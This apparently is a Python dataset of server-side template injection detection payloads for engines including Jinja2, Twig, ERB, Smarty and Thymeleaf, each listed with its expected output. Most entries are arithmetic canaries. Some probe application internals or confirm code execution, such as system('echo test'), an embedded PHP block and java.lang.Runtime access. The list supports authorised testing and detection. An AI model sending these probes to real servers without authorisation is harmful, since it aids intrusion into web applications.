"""
Server-Side Template Injection Payload Dataset
For authorized security testing only.
"""

# Each entry: (payload, expected_output, [engine_names])
CANARIES = [
    # Jinja2 / Twig / Nunjucks
    {"payload": "{{7*7}}", "expected": "49", "engines": ["Jinja2", "Twig", "Nunjucks"]},
    {"payload": "{{7*'7'}}", "expected": "7777777", "engines": ["Jinja2"]},
    {"payload": "{{config}}", "expected": "<Config", "engines": ["Jinja2"]},
    {"payload": "{{self.__class__}}", "expected": "class", "engines": ["Jinja2"]},
    {"payload": "{{request.application.__globals__}}", "expected": "os", "engines": ["Jinja2"]},
    # Twig specific
    {"payload": "{{7*7}}", "expected": "49", "engines": ["Twig"]},
    {"payload": "{{dump(app)}}", "expected": "AppVariable", "engines": ["Twig"]},
    # Freemarker
    {"payload": "${7*7}", "expected": "49", "engines": ["Freemarker", "Velocity"]},
    {"payload": "${3+3}", "expected": "6", "engines": ["Freemarker"]},
    # ERB / EJS
    {"payload": "<%= 7*7 %>", "expected": "49", "engines": ["ERB", "EJS"]},
    {"payload": "<%= system('echo test') %>", "expected": "test", "engines": ["ERB"]},
    # Pug / Jade
    {"payload": "#{7*7}", "expected": "49", "engines": ["Ruby", "Pug"]},
    {"payload": "#{3*3}", "expected": "9", "engines": ["Ruby", "Pug"]},
    # Mako
    {"payload": "${7*7}", "expected": "49", "engines": ["Mako"]},
    # Smarty
    {"payload": "{7*7}", "expected": "49", "engines": ["Smarty"]},
    {"payload": "{php}echo 'test';{/php}", "expected": "test", "engines": ["Smarty"]},
    # Tornado
    {"payload": "{{7*7}}", "expected": "49", "engines": ["Tornado"]},
    # Django (limited)
    {"payload": "{{7|add:7}}", "expected": "14", "engines": ["Django"]},
    # Handlebars
    {"payload": "{{#with 'hello'}}{{this}}{{/with}}", "expected": "hello", "engines": ["Handlebars"]},
    # Thymeleaf
    {"payload": "${T(java.lang.Runtime).getRuntime()}", "expected": "java.lang.Runtime", "engines": ["Thymeleaf"]},
    # Additional detection canaries
    {"payload": "{{7*7}}", "expected": "49", "engines": ["Generic"]},
    {"payload": "${7*7}", "expected": "49", "engines": ["Generic"]},
    {"payload": "<%= 7*7 %>", "expected": "49", "engines": ["Generic"]},
    {"payload": "#{7*7}", "expected": "49", "engines": ["Generic"]},
    {"payload": "{7*7}", "expected": "49", "engines": ["Generic"]},
]
